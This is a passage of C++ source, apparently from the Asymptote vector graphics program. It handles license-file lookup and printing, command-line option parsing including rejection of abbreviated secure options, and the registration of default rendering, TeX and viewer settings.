// Resolve the directory containing the license files at runtime.  The first
// of these that holds LICENSE is used:
// 1. dirname(argv0)/doc/licenses -- build tree / relocatable layout;
// 2. TeX Live (KPSEWHICH) builds: <TEXMFMAIN>/doc/asymptote/licenses.
//    --licenses is parsed before initDir() sets docdir from kpathsea, so ask
//    kpsewhich here, the same way;
// 3. the compile-time install path ASYMPTOTE_LICENSEDIR.
// If none does, the result is the directory whose missing files get reported:
// the texmf one if kpsewhich answered, since for a TeX Live binary the
// compiled-in path is a path on the build machine; otherwise the compiled-in one.
string resolveLicenseDir() {
  string texmfDir;
  if (argv0) {
    string local = stripFile(string(argv0)) + "doc" + dirsep + "licenses";
    if (isLicenseDir(local))
      return local;
#ifdef KPSEWHICH
    string texmf = texmfMain();
    if (!texmf.empty()) {
      texmfDir = texmfDocdir(texmf) + dirsep + "licenses";
      if (isLicenseDir(texmfDir))
        return texmfDir;
    }
#endif
  }
  string compiled = compiledLicenseDir();
  if (isLicenseDir(compiled))
    return compiled;
  if (!texmfDir.empty())
    return texmfDir;
  return compiled;
}

// Print the contents of a file to out. Returns true on success.
bool printLicenseFile(const string& path, ostream& out) {
  std::ifstream f(path.c_str());
  if (!f.is_open()) return false;
  out << f.rdbuf();
  return true;
}

// Print the full license text, reading from license files at runtime.
// Returns true if all files were found and printed, false otherwise.
bool printLicensesFull(ostream& out) {
  string ldir = resolveLicenseDir();
  int missing = 0;

  auto requireFile = [&](const string& filename, const string& desc) -> bool {
    string path = ldir + dirsep + filename;
    if (!printLicenseFile(path, out)) {
      cerr << argv0 << ": license file not found: " << path << "\n";
      cerr << "  (" << desc << ")\n";
      ++missing;
      return false;
    }
    return true;
  };

  // Platform-conditional preamble
#if defined(_WIN32)
  out <<
    "\nAsymptote is free software under the GNU General Public License,\n"
    "version 3 or later. Source code: https://github.com/vectorgraphics/asymptote/\n"
    "\n"
    "[The source code and non-Windows binaries are available under the more\n"
    "permissive LGPL; see README.]\n"
    "\n"
    "The full text of the GNU General Public License (version 3) is reproduced below,\n"
    "followed by the copyright notices and license terms for all incorporated\n"
    "third-party components.\n";
#else
  out <<
    "\nAsymptote is free software under the GNU Lesser General Public License,\n"
    "version 3 or later. Source code: https://github.com/vectorgraphics/asymptote/\n"
    "\n"
    "The full texts of the GNU Lesser General Public License (version 3) and the\n"
    "GNU General Public License (version 3) are reproduced below, followed by the\n"
    "copyright notices and license terms for all incorporated third-party components.\n"
    "\n"
    "========================================================================\n"
    "GNU LESSER GENERAL PUBLIC LICENSE, Version 3\n"
    "========================================================================\n";
  requireFile("LICENSE.LESSER",
    "Asymptote -- GNU Lesser General Public License v3+");
#endif

  out <<
    "\n"
    "========================================================================\n"
    "GNU GENERAL PUBLIC LICENSE, Version 3\n"
    "========================================================================\n";
  requireFile("LICENSE",
    "Asymptote -- GNU General Public License v3+");

  out <<
    "\n"
    "========================================================================\n"
    "THIRD-PARTY COMPONENT LICENSES\n"
    "========================================================================\n"
    "\n"
    "This binary incorporates the following third-party components. The full\n"
    "copyright notices and license terms required for binary redistribution are\n"
    "reproduced below.\n";

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "span.hpp -- Boost Software License 1.0\n"
    "Martin Moene <https://github.com/martinmoene/span-lite>\n"
    "------------------------------------------------------------------------\n";
  requireFile("span-LICENSE.txt",
    "span.hpp -- Boost Software License 1.0 -- Martin Moene");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "wyhash -- The Unlicense (Public Domain)\n"
    "Wang Yi <https://github.com/wangyi-fudan/wyhash>\n"
    "------------------------------------------------------------------------\n";
  requireFile("wyhash-UNLICENSE.txt",
    "wyhash -- The Unlicense -- Wang Yi");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "Boehm-Demers-Weiser Garbage Collector -- Custom permissive license\n"
    "Hans-J. Boehm, Alan J. Demers, Xerox Corporation, Silicon Graphics,\n"
    "Hewlett-Packard Development Company, Ivan Maidanski, Fergus Henderson\n"
    "<https://www.hboehm.info/gc/>\n"
    "(The project ships no standalone license file; the copyright notices and\n"
    "license terms are reproduced below as published in the upstream README.md.)\n"
    "------------------------------------------------------------------------\n";
  requireFile("gc-LICENSE.txt",
    "Boehm GC -- Custom permissive license -- https://www.hboehm.info/gc/");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "LspCpp -- MIT License\n"
    "kuafuwang <https://github.com/kuafuwang/LspCpp>\n"
    "------------------------------------------------------------------------\n";
  requireFile("LspCpp-LICENSE.txt",
    "LspCpp -- MIT License -- https://github.com/kuafuwang/LspCpp");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "libatomic_ops -- MIT License (core) / GPL-2.0 (gpl extension library)\n"
    "Xerox Corporation, Silicon Graphics, Hewlett-Packard, Ivan Maidanski,\n"
    "and contributors <https://github.com/ivmai/libatomic_ops>\n"
    "------------------------------------------------------------------------\n";
  requireFile("libatomic_ops-LICENSE.txt",
    "libatomic_ops -- MIT License (core) -- https://github.com/ivmai/libatomic_ops");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "(libatomic_ops GPL-2.0 extension library license)\n"
    "------------------------------------------------------------------------\n";
  requireFile("libatomic_ops-COPYING.txt",
    "libatomic_ops -- GPL-2.0 (gpl extension) -- https://github.com/ivmai/libatomic_ops");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "GLEW -- BSD 3-Clause License\n"
    "Nigel Stewart, Milan Ikits, Marcelo E. Magallon, Lev Povalahev,\n"
    "Brian Paul, The Khronos Group <https://glew.sourceforge.net/>\n"
    "------------------------------------------------------------------------\n";
  requireFile("glew-LICENSE.txt",
    "GLEW -- BSD 3-Clause License -- https://glew.sourceforge.net/");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "TinyEXR -- BSD 3-Clause License\n"
    "Syoyo Fujita and contributors <https://github.com/syoyo/tinyexr>\n"
    "------------------------------------------------------------------------\n";
  requireFile("tinyexr-LICENSE.txt",
    "TinyEXR -- BSD 3-Clause License -- https://github.com/syoyo/tinyexr");

  out <<
    "\n"
    "------------------------------------------------------------------------\n"
    "gl-matrix -- Zlib License\n"
    "Brandon Jones, Colin MacKenzie IV and contributors <https://github.com/toji/gl-matrix>\n"
    "------------------------------------------------------------------------\n";
  requireFile("gl-matrix-LICENSE.md",
    "gl-matrix -- Zlib License -- https://github.com/toji/gl-matrix");

  return missing == 0;
}

} // namespace

struct licensesOption : public option {
  licensesOption(string name, char code, string desc)
    : option(name, code, noarg, desc, true) {}

  // Accept an optional "=full" argument (long option only).
  void longopt(c_option &o) override {
    o.name=name.c_str();
    o.has_arg=optional_argument;
    o.flag=0;
    o.val=0;
  }

  bool getOption() override {
    version();
    if (optarg && string(optarg) == "full") {
      bool success = printLicensesFull(cerr);
      exit(success ? 0 : 1);
    } else {
      cerr << licensesSummary;
    }
    exit(0);

    // Unreachable code.
    return true;
  }
};

struct divisorOption : public option {
  divisorOption(string name, char code, string argname, string desc)
    : option(name, code, argname, desc) {}

  bool getOption() {
    try {
#ifdef USEGC
      Int n=lexical::cast<Int>(optarg);
      if(n > 0) GC_set_free_space_divisor((GC_word) n);
#endif
    } catch (lexical::bad_cast&) {
      error("option requires an int as an argument");
      return false;
    }
    return true;
  }
};

// For security reasons, these options aren't fields of the settings module.
struct stringOption : public option {
  char **variable;
  stringOption(string name, char code, string argname,
               string desc, char **variable)
    : option(name, code, argname, desc, true), variable(variable) {}

  bool getOption() {
    *variable=optarg;
    return true;
  }
};

string build_optstring() {
  string s;
  for (codeMap_t::iterator p=codeMap.begin(); p !=codeMap.end(); ++p)
    s +=p->second->optstring();

  return s;
}

c_option *build_longopts() {
  size_t n=optionsMap.size();

  c_option *longopts=new(UseGC) c_option[n+1];
  Int i=0;
  for (optionsMap_t::iterator p=optionsMap.begin();
       p !=optionsMap.end();
       ++p, ++i)
    p->second->longopt(longopts[i]);

  longopts[n].name=NULL;
  longopts[n].has_arg=0;
  longopts[n].flag=NULL;
  longopts[n].val=0;

  return longopts;
}

void resetOptions()
{
  for(optionsMap_t::iterator opt=optionsMap.begin(); opt != optionsMap.end();
      ++opt)
    if(opt->first != "config" && opt->first != "dir" && opt->first != "sysdir")
      opt->second->reset();
}

void getOptions(int argc, char *argv[])
{
  bool syntax=false;
  optind=0;

  string optstring=build_optstring();
  //cerr << "optstring: " << optstring << endl;
  c_option *longopts=build_longopts();
  int long_index = 0;

  // Reject abbreviated names for secure options.  We must do this in a
  // pre-scan of argv *before* calling getopt_long_only, because GNU getopt
  // permutes argv in place and defers the swaps until it finishes -- so
  // reading argv[optind] after a call does not reliably give back the
  // option string that was actually processed.
  for (int i = 1; i < argc && !syntax; ++i) {
    const char *arg = argv[i];
    if (arg[0] != '-' || arg[1] == '\0')
      continue;  // not an option-like argument

    // Extract the option-name portion (strip leading dashes and any =value).
    const char *name_start = (arg[1] == '-') ? arg + 2 : arg + 1;
    string name(name_start);
    size_t eqpos = name.find('=');
    if (eqpos != string::npos)
      name = name.substr(0, eqpos);
    if (name.empty())
      continue;

    // If it is a single character present in the optstring it is a short
    // option (e.g. -f), not a long-option abbreviation -- skip it.
    if (name.length() == 1 && optstring.find(name[0]) != string::npos)
      continue;

    // Check whether this name is a *proper* prefix of any secure option's
    // full name.  If so, the user typed an abbreviation we must reject.
    for (optionsMap_t::iterator p = optionsMap.begin();
         p != optionsMap.end(); ++p) {
      if (!p->second->isSecure())
        continue;
      const string &full = p->first;
      if (name.length() < full.length() &&
          full.compare(0, name.length(), name) == 0) {
        cerr << argv0 << ": unrecognized option '" << arg << "'" << endl;
        syntax = true;
        break;
      }
    }
  }

  errno=0;
  for(;;) {
    int c = getopt_long_only(argc,argv,
                             optstring.c_str(), longopts, &long_index);
    if (c == -1)
      break;

    if (c == 0) {
      const char *name=longopts[long_index].name;
      if (!optionsMap[name]->getOption())
        syntax=true;
    }
    else if (codeMap.find((char)c) != codeMap.end()) {
      //cerr << "char option: " << (char)c << endl;
      if (!codeMap[(char)c]->getOption())
        syntax=true;
    }
    else {
      syntax=true;
    }

    if (showVersion) {
      // Don't exit yet -- continue parsing remaining options
    }

    errno=0;
  }

  if (showVersion) {
    // Don't exit yet -- continue parsing remaining options, then exit
    // from setOptions() after setPath() has been called so that the
    // renderer can locate its shared libraries.
  }

  if (syntax)
    reportSyntax();
}

#ifdef USEGC
void no_GCwarn(char *, GC_word)
{
}
#endif

array* stringArray(const char **s)
{
  size_t count=0;
  while(s[count])
    ++count;
  array *a=new array(count);
  for(size_t i=0; i < count; ++i)
    (*a)[i]=string(s[i]);
  return a;
}

void initSettings() {
  static bool initialize=true;
  if(initialize) {
#if defined(_WIN32)
    queryRegistry();
#endif
    initialize=false;
  }

  settingsModule=new types::dummyRecord(symbol::literalTrans("settings"));

// Default mouse bindings

// LEFT: rotate
// SHIFT LEFT: zoom
// CTRL LEFT: shift
// ALT LEFT: pan
  const char *leftbutton[]={"rotate","zoom","shift","pan",NULL};

// MIDDLE:
  const char *middlebutton[]={NULL};

// RIGHT: zoom
// SHIFT RIGHT: rotateX
// CTRL RIGHT: rotateY
// ALT RIGHT: rotateZ
  const char *rightbutton[]={"zoom","rotateX","rotateY","rotateZ",NULL};

// WHEEL_UP: zoomin
  const char *wheelup[]={"zoomin",NULL};

// WHEEL_DOWN: zoomout
  const char *wheeldown[]={"zoomout",NULL};

  addOption(new stringArraySetting("leftbutton", stringArray(leftbutton)));
  addOption(new stringArraySetting("middlebutton", stringArray(middlebutton)));
  addOption(new stringArraySetting("rightbutton", stringArray(rightbutton)));
  addOption(new stringArraySetting("wheelup", stringArray(wheelup)));
  addOption(new stringArraySetting("wheeldown", stringArray(wheeldown)));
  addOption(new stringArraySetting("suppress", new array));

  addOption(new warnSetting("warn", 0, "str", "Enable warning"));

  multiOption *view=new multiOption("View", 'V', "View output");
  view->add(new boolSetting("batchView", 0, "View output in batch mode",
                            msdos));
  view->add(new boolSetting("multipleView", 0,
                            "View output from multiple batch-mode files",
                            false));
  view->add(new boolSetting("interactiveView", 0,
                            "View output in interactive mode", true));
  addOption(view);
  addOption(new stringSetting("outformat", 'f', "format",
                              "Convert each output file to specified format",
                              ""));
  addOption(new boolSetting("svgemulation", 0,
                            "Emulate unimplemented SVG shading", true));
  addOption(new boolSetting("prc", 0,
                            "Embed 3D PRC graphics in PDF output", false));
  addOption(new boolSetting("v3d", 0,
                            "Embed 3D V3D graphics in PDF output", false));
  addOption(new boolSetting("toolbar", 0,
                            "Show 3D toolbar in PDF output", true));
  addOption(new boolSetting("axes3", 0,
                            "Show 3D axes in PDF output", true));
  addOption(new boolSetting("ibl", 0,
                            "Enable environment map image-based lighting", false));
  addOption(new envSetting("image", "snowyField", "str",
                           "Environment image name"));
  addOption(new envSetting("imageDir", "ibl", "str",
                           "Environment image library directory"));
  addOption(new envSetting("imageURL", defaultImageURL,
                           "str", "Environment image library URL"));
  addOption(new realSetting("render", 0, "n",
                            "Render 3D graphics using n pixels per bp",
                            havegl ? 2.0 : 0.0));
  addOption(new realSetting("devicepixelratio", 0, "n", "", 0.0));
  addOption(new IntSetting("antialias", 0, "n",
                           "Antialiasing width for rasterized output", 2));
  addOption(new IntSetting("multisample", 0, "n",
                           "Multisampling width for screen images", 4));
  addOption(new boolSetting("fxaa", 0,
                           "Enable FXAA. Multisampling is turned off if FXAA is enabled", false));
  addOption(new boolSetting("vsync", 0,
                           "Vertically synchronize with monitor", false));
  addOption(new boolSetting("srgb", 0,
                            "Render 3D images in sRGB space", false));
  addOption(new boolSetting("offscreen", 0,
                            "Use offscreen rendering", false));
  addOption(new envSetting("device", "", "str",
                           "Vulkan device, by index or name (see asy -vv)"));
  addOption(new boolSetting("twosided", 0,
                            "Use two-sided 3D lighting model for rendering",
                            true));
  addOption(new boolSetting("GPUindexing", 0,
                            "Compute indexing partial sums on GPU", true));
  addOption(new boolSetting("GPUinterlock", 0,
                            "Use fragment shader interlock", true));
  addOption(new boolSetting("GPUdepthPrepass", 0,
                            "Capture opaque fragments into a framebuffer attachment during the opaque draw instead of demoting them into the transparent fragment lists; requires !GPUinterlock, !GPUcompress, !fxaa and multisample=1",
                            false));
  addOption(new boolSetting("GPUcompress", 0,
                            "Compress GPU transparent fragment counts",
                            false));
  addOption(new IntSetting("GPUlocalSize", 0, "n",
                           "Compute shader local size", 256));
  addOption(new IntSetting("GPUblockSize", 0, "n",
                           "Compute shader block size", 8));
  addOption(new IntSetting("maxFramesInFlight", 0, "n",
                           "Maximum frames queued to the GPU", 3));

  addOption(new pairSetting("position", 0, "pair",
                            "Initial 3D rendering screen position"));
  addOption(new pairSetting("maxviewport", 0, "pair",
                            "Maximum viewport size",pair(0,0)));
  addOption(new pairSetting("viewportmargin", 0, "pair",
                            "Horizontal and vertical 3D viewport margin",
                            pair(0.5,0.5)));
  addOption(new boolSetting("webgl2", 0,
                            "Use webgl2 if available", false));
  addOption(new boolSetting("absolute", 0,
                            "Use absolute WebGL dimensions", false));
  addOption(new pairSetting("maxtile", 0, "pair",
                            "Maximum rendering tile size",pair(1024,768)));
  addOption(new boolSetting("iconify", 0,
                            "", false));
  addOption(new boolSetting("thick", 0,
                            "Render thick 3D lines", true));
  addOption(new boolSetting("thin", 0,
                            "Render thin 3D lines", true));
  addOption(new boolSetting("autobillboard", 0,
                            "3D labels always face viewer by default", true));
  addOption(new boolSetting("threads", 0,
                            "Use POSIX threads for 3D rendering", true));
  addOption(new boolSetting("vulkan", 0,
                            "Use Vulkan renderer if available", true));
  addOption(new boolSetting("fitscreen", 0,
                            "Fit rendered image to screen", true));
  addOption(new boolSetting("interactiveWrite", 0,
                            "Write expressions entered at the prompt to stdout",
                            true));
  addOption(new helpOption("help", 'h', "Show summary of options"));
  addOption(new helpOption("environment", 'e', "Show summary of environment settings"));
  addOption(new versionOption("version", 0, "Show version"));
  addOption(new licensesOption("licenses", 0, "Show license and third-party attribution"));

  addOption(new pairSetting("offset", 'O', "pair", "PostScript offset"));
  addOption(new pairSetting("aligndir", 0, "pair",
                            "Directional page alignment (overrides align)"));
  addOption(new alignSetting("align", 'a', "C|B|T|Z",
                             "Center, Bottom, Top, or Zero page alignment",
                             "C"));

  addOption(new boolrefSetting("debug", 'd', "Enable debugging messages and traceback",&debug));
  addOption(new incrementSetting("verbose", 'v',
                                 "Increase verbosity level (can specify multiple times)", &verbose));
  // Resolve ambiguity with --version
  addOption(new incrementOption("vv", 0,"", &verbose,2));
  addOption(new incrementOption("novv", 0,"", &verbose,-2));

  addOption(new boolSetting("keep", 'k', "Keep intermediate files"));
  addOption(new boolSetting("keepaux", 0,
                            "Keep intermediate LaTeX .aux files"));
  addOption(new engineSetting("tex", 0, "engine",
                              "latex|pdflatex|xelatex|lualatex|tex|pdftex|luatex|context|none",
                              "latex"));

  addOption(new boolSetting("twice", 0,
                            "Run LaTeX twice (to resolve references)"));
  addOption(new boolSetting("inlinetex", 0, "Generate inline TeX code"));
  addOption(new boolSetting("embed", 0, "Embed rendered preview image", true));
  addOption(new boolSetting("auto3D", 0, "Automatically activate 3D scene",
                            true));
  addOption(new boolSetting("autoplay", 0, "Autoplay 3D WebGL animations", true));
  addOption(new boolSetting("loop", 0, "Loop 3D animations", false));
  addOption(new boolSetting("interrupt", 0, "", false));
  addOption(new boolSetting("animating", 0, "", false));
  addOption(new boolSetting("reverse", 0, "reverse 3D animations", false));

  addOption(new boolSetting("inlineimage", 0,
                            "Generate inline embedded image"));
  addOption(new boolSetting("compress", 0,
                            "Compress images in PDF output", true));
  addOption(new boolSetting("parseonly", 'p', "Parse file"));
  addOption(new boolSetting("translate", 's',
                            "Show translated virtual machine code"));
  addOption(new boolSetting("tabcompletion", 0,
                            "Interactive prompt auto-completion", true));
  addOption(new realSetting("prerender", 0, "resolution",
                            "Prerender V3D objects (0 implies vector output)", 0));
  addOption(new boolSetting("lossy", 0,
                            "Use single precision for V3D reals", false));
  addOption(new boolSetting("listvariables", 'l',
                            "List available global functions and variables"));
  addOption(new boolSetting("where", 0,
                            "Show where listed variables are declared"));

  multiOption *mask=new multiOption("mask", 'm',
                                    "Mask fpu exceptions");
  mask->add(new boolSetting("batchMask", 0,
                            "Mask fpu exceptions in batch mode", false));
  mask->add(new boolSetting("interactiveMask", 0,
                            "Mask fpu exceptions in interactive mode", true));
  addOption(mask);

  addOption(new boolrefSetting("bw", 0,
                               "Convert all colors to black and white",&bw));
  addOption(new boolrefSetting("gray", 0, "Convert all colors to grayscale",
                               &gray));
  addOption(new boolrefSetting("rgb", 0, "Convert cmyk colors to rgb",&rgb));
  addOption(new boolrefSetting("cmyk", 0, "Convert rgb colors to cmyk",&cmyk));

  addSecureSetting(new boolrefSetting("safe", 0, "Disable system call",
                                      &safe, true));
  addSecureSetting(new boolrefSetting("globalwrite", 0,
                                      "Allow write to other directory",
                                      &globalWrite, false));
  addSecureSetting(new boolrefSetting("globalread", 0,
                                      "Allow read from other directory",
                                      &globalRead, true));
  addSecureSetting(new boolrefSetting("curlAfterRead", 0,
                                      "Allow libcurl after reading local files via input()",
                                      &curlOverride, false));
  addSecureSetting(new stringSetting("outname", 'o', "name",
                                     "Alternative output directory/file prefix"));
  addOption(new stringOption("cd", 0, "directory", "Set current directory",
                             &startpath));

  addOption(new compactSetting("compact", 0,
                               "Conserve memory at the expense of speed",
                               &compact));
  addOption(new divisorOption("divisor", 0, "n",
                              "Garbage collect using purge(divisor=n) [2]"));

  addOption(new stringSetting("prompt", 0,"str","Prompt","> "));
  addOption(new stringSetting("prompt2", 0,"str",
                              "Continuation prompt for multiline input ",
                              ".."));
  addOption(new boolSetting("multiline", 0,
                            "Input code over multiple lines at the prompt"));
  addOption(new boolrefSetting("xasy", 0,
                            "Interactive mode for xasy",&xasy));
  addOption(new boolrefSetting("keys", 0,
                            "Generate WebGL keys",&keys));

  addOption(new boolSetting("lsp", 0, "Interactive mode for the Language Server Protocol"));
  addOption(new envSetting("lspport", ""));
  addOption(new envSetting("lsphost", "127.0.0.1"));

  addOption(new boolSetting("wsl", 0, "Run asy under the Windows Subsystem for Linux"));

  addOption(new boolSetting("wait", 0,
                            "Wait for child processes to finish before exiting"));
  addOption(new IntSetting("inpipe", 0, "n","Input pipe",-1));
  addOption(new IntSetting("outpipe", 0, "n","Output pipe",-1));
  addOption(new boolSetting("exitonEOF", 0, "Exit interactive mode on EOF",
                            true));

  addOption(new boolSetting("quiet", 'q',
                            "Suppress welcome text and noninteractive stdout"));
  addOption(new boolSetting("localhistory", 0,
                            "Use a local interactive history file"));
  addOption(new IntSetting("historylines", 0, "n",
                           "Retain n lines of history",1000));
  addOption(new IntSetting("scroll", 0, "n",
                           "Scroll standard output n lines at a time",0));
  addOption(new IntSetting("level", 0, "n", "Postscript level",3));
  addOption(new boolSetting("autoplain", 0,
                            "Enable automatic importing of plain",
                            true));
  addOption(new boolSetting("autorotate", 0,
                            "Enable automatic PDF page rotation",
                            false));
  addOption(new boolSetting("offline", 0,
                            "Produce offline html files",false));
  addOption(new boolSetting("pdfreload", 0,
                            "Automatically reload document in pdfviewer",
                            false));
  addOption(new IntSetting("pdfreloaddelay", 0, "usec",
                           "Delay before attempting initial pdf reload"
                           ,750000));
  addOption(new envSetting("autoimport", "", "str",
                           "Module to automatically import"));
  addOption(new userSetting("command", 'c', "str",
                            "Command to autoexecute"));
  addOption(new userSetting("user", 'u', "str",
                            "General purpose user string"));

  addOption(new realSetting("zoomfactor", 0, "factor", "Zoom step factor",
                            1.05));
  addOption(new realSetting("zoomThreshold", 0, "threshold",
                            "Zoom remesh threshold", 0.02));
  addOption(new realSetting("zoomPinchFactor", 0, "n",
                            "WebGL zoom pinch sensitivity", 10));
  addOption(new realSetting("zoomPinchCap", 0, "limit",
                            "WebGL maximum zoom pinch", 100));
  addOption(new realSetting("zoomstep", 0, "step", "Mouse motion zoom step",
                            0.1));
  addOption(new realSetting("shiftHoldDistance", 0, "n",
                            "WebGL touch screen distance limit for shift mode",
                            20));
  addOption(new realSetting("shiftWaitTime", 0, "ms",
                            "WebGL touch screen shift mode delay",
                            200));
  addOption(new realSetting("vibrateTime", 0, "ms",
                            "WebGL shift mode vibrate duration",
                            25));
  addOption(new realSetting("spinstep", 0, "deg/s", "Spin speed",
                            60.0));
  addOption(new realSetting("framerate", 0, "frames/s", "Animation speed",
                            30.0));
  addOption(new realSetting("resizestep", 0, "step", "Resize step", 1.2));
  addOption(new IntSetting("digits", 0, "n",
                           "Default output file precision", 7));

  addOption(new realSetting("paperwidth", 0, "bp", "Default page width"));
  addOption(new realSetting("paperheight", 0, "bp", "Default page height"));

  addOption(new stringSetting("dvipsOptions", 0, "str", ""));
  addOption(new stringSetting("dvisvgmOptions", 0, "str", "", "--optimize"));
  addOption(new boolSetting("dvisvgmMultipleFiles", 0,
                            "dvisvgm supports multiple files", true));
  addOption(new stringSetting("convertOptions", 0, "str", ""));
  addOption(new stringSetting("gsOptions", 0, "str", ""));
  addOption(new stringSetting("htmlviewerOptions", 0, "str", ""));
  addOption(new stringSetting("psviewerOptions", 0, "str", ""));
  addOption(new stringSetting("pdfviewerOptions", 0, "str", ""));
  addOption(new stringSetting("pdfreloadOptions", 0, "str", ""));
  addOption(new stringSetting("glOptions", 0, "str", ""));
  addOption(new stringSetting("hyperrefOptions", 0, "str",
                              "","setpagesize=false,unicode,pdfborder=0 0 0"));

  addOption(new envSetting("config","config."+suffix));
  addOption(new envSetting("htmlviewer", defaultHTMLViewer));
  addOption(new envSetting("pdfviewer", defaultPDFViewer));
  addOption(new envSetting("psviewer", defaultPSViewer));
  addOption(new envSetting("gs", defaultGhostscript));
  addOption(new envSetting("libgs", defaultGhostscriptLibrary));
  addOption(new envSetting("epsdriver", defaultEPSdriver));
  addOption(new envSetting("psdriver", defaultPSdriver));
  addOption(new envSetting("pngdriver", defaultPNGdriver));
  addOption(new envSetting("asygl", defaultAsyGL));
  addOption(new envSetting("texpath", ""));
  addOption(new envSetting("texcommand", ""));
  addOption(new envSetting("dvips", "dvips"));
  addOption(new envSetting("dvisvgm", "dvisvgm"));
  addOption(new envSetting("convert", "magick"));
  addOption(new envSetting("display", defaultDisplay));
  addOption(new envSetting("animate", defaultAnimate));
  addOption(new envSetting("papertype", "letter"));
  addOption(new envSetting("dir", ""));
  addOption(new envSetting("sysdir", systemDir));
  addOption(new envSetting("textcommand","groff"));
  addOption(new envSetting("textcommandOptions","-e -P -b16"));
  addOption(new envSetting("textextension", "roff"));
  addOption(new envSetting("textoutformat", "ps"));
  addOption(new envSetting("textprologue", ".EQ\ndelim $$\n.EN"));
  addOption(new envSetting("textinitialfont", ".fam T\n.ps 12"));
  addOption(new envSetting("textepilogue", ".bp"));
}

// Access the arguments once options have been parsed.
int numArgs() { return argCount; }
char *getArg(int n) { return argList[n]; }

void setInteractive()
{
  if(xasy && getSetting<Int>("outpipe") < 0) {
    cerr << "Missing outpipe." << endl;
    exit(-1);
  }

  bool lspmode=getSetting<bool>("lsp");

  if(numArgs() == 0 && !getSetting<bool>("listvariables") &&
     getSetting<string>("command").empty() &&
     (isatty(STDIN_FILENO) || xasy || lspmode))
    interact::interactive=true;

  if(getSetting<bool>("localhistory"))
    historyname=string(getPath())+dirsep+"."+suffix+"_history";
  else {
#if defined(_WIN32)
    bool mkdirResult = CreateDirectoryA(initdir.c_str(), nullptr);
    bool mkdirSuccess = mkdirResult || GetLastError() == ERROR_ALREADY_EXISTS;
#else
    int mkdirResult = mkdir(initdir.c_str(),0777);
    bool mkdirSuccess = mkdirResult == 0 || errno == EEXIST;
#endif
    if(!mkdirSuccess)
      cerr << "failed to create directory "+initdir+"." << endl;
    historyname=initdir+"/history";
  }
  if(!quiet && verbose > 1)
    cerr << "Using history " << historyname << endl;
}

bool view()
{
  if (interact::interactive)
    return getSetting<bool>("interactiveView");
  else
    return getSetting<bool>("batchView") &&
      (numArgs() == 1 || getSetting<bool>("multipleView"));
}

bool trap()
{
  if (interact::interactive)
    return !getSetting<bool>("interactiveMask");
  else
    return !getSetting<bool>("batchMask");
}

string outname()
{
  string name=getSetting<string>("outname");
  if(name.empty() && interact::interactive) return standardprefix;
  if(msdos) backslashToSlash(name);
  return name;
}

string lookup(const string& symbol)
{
  string s;
  mem::vector<string> cmd;
  string kpsewhich="kpsewhich";
  string fullname=stripFile(argv0)+kpsewhich;
  std::ifstream exists(fullname.c_str());
  if(!exists) fullname=kpsewhich;
  cmd.push_back(fullname);
  cmd.push_back("--var-value="+symbol);
  iopipestream pipe(cmd);
  pipe >> s;
  size_t n=s.find('\r');
  if(n != string::npos)
    s.erase(n,1);
  n=s.find('\n');
  if(n != string::npos)
    s.erase(n,1);
  return s;
}

void initDir() {
#ifdef KPSEWHICH
  // TeXLive build: the data directory is defined only by kpathsea, so look
  // it up with kpsewhich unless the user supplied -sysdir or ASYMPTOTE_SYSDIR.
  // Other builds never run this, and there an empty sysdir can only come
  // from an explicit -sysdir "".
  if(getSetting<string>("sysdir").empty()) {
    string texmf=texmfMain();
    if(!texmf.empty()) {
      docdir=texmfDocdir(texmf);
      Setting("sysdir")=texmf+"asymptote";
      string s=lookup("ASYMPTOTE_HOME");
      if(s.size() > 1)
        initdir=s;
    }
  }
#endif

  if(initdir.empty())
    initdir=Getenv("ASYMPTOTE_HOME",msdos);

  if(initdir.empty())
    initdir=Getenv(HOME.c_str(),msdos)+dirsep+"."+suffix;

#if defined(_WIN32)
  DWORD dirAttrib = GetFileAttributesA(initdir.c_str());
  bool dirExists = dirAttrib != INVALID_FILE_ATTRIBUTES && ((dirAttrib & FILE_ATTRIBUTE_DIRECTORY) != 0);
#else
  bool dirExists = access(initdir.c_str(),F_OK) == 0;
#endif

  if(dirExists) {
    if(!quiet && verbose > 1)
      cerr << "Using configuration directory " << initdir << endl;
  }
}

void setPath() {
  searchPath.clear();
  searchPath.push_back(".");
  string asydir=getSetting<string>("dir");
  if(asydir != "") {
    size_t p,i=0;
    while((p=asydir.find(pathSeparator,i)) < string::npos) {
      if(p > i) searchPath.push_back(asydir.substr(i,p-i));
      i=p+1;
    }
    if(i < asydir.length()) searchPath.push_back(asydir.substr(i));
  }
#if defined(_WIN32)
  DWORD dirAttrib = GetFileAttributesA(initdir.c_str());
  bool dirExists = dirAttrib != INVALID_FILE_ATTRIBUTES && ((dirAttrib & FILE_ATTRIBUTE_DIRECTORY) != 0);
#else
  bool dirExists = access(initdir.c_str(),F_OK) == 0;
#endif

  if(dirExists)
    searchPath.push_back(initdir);
  string sysdir=getSetting<string>("sysdir");
  if(sysdir != "")
    searchPath.push_back(sysdir);
  searchPath.push_back(docdir+"/examples");
}

void SetPageDimensions() {
  string paperType=getSetting<string>("papertype");

  if(paperType.empty() &&
     getSetting<double>("paperwidth") != 0.0 &&
     getSetting<double>("paperheight") != 0.0) return;

  if(paperType == "letter") {
    Setting("paperwidth")=8.5*inches;
    Setting("paperheight")=11.0*inches;
  } else {
    Setting("paperwidth")=21.0*cm;
    Setting("paperheight")=29.7*cm;

    if(paperType != "a4") {
      cerr << "Unknown paper size \'" << paperType << "\'; assuming a4."
           << endl;
      Setting("papertype")=string("a4");
    }
  }
}

bool xe(const string& texengine)
{
  return texengine == "xelatex";
}

bool lua(const string& texengine)
{
  return texengine == "luatex" || texengine == "lualatex";
}

bool context(const string& texengine)
{
  return texengine == "context";
}

bool pdf(const string& texengine)
{
  return texengine == "pdflatex" || texengine == "pdftex" || xe(texengine) ||
    lua(texengine) || context(texengine);
}

bool latex(const string& texengine)
{
  return texengine == "latex" || texengine == "pdflatex" ||
    texengine == "xelatex" || texengine == "lualatex";
}

string nativeformat()
{
  return pdf(getSetting<string>("tex")) ? "pdf" : "eps";
}

string defaultformat()
{
  string format=getSetting<string>("outformat");
  return (format.empty()) ? nativeformat() : format;
}

// TeX special command to set up currentmatrix for typesetting labels.
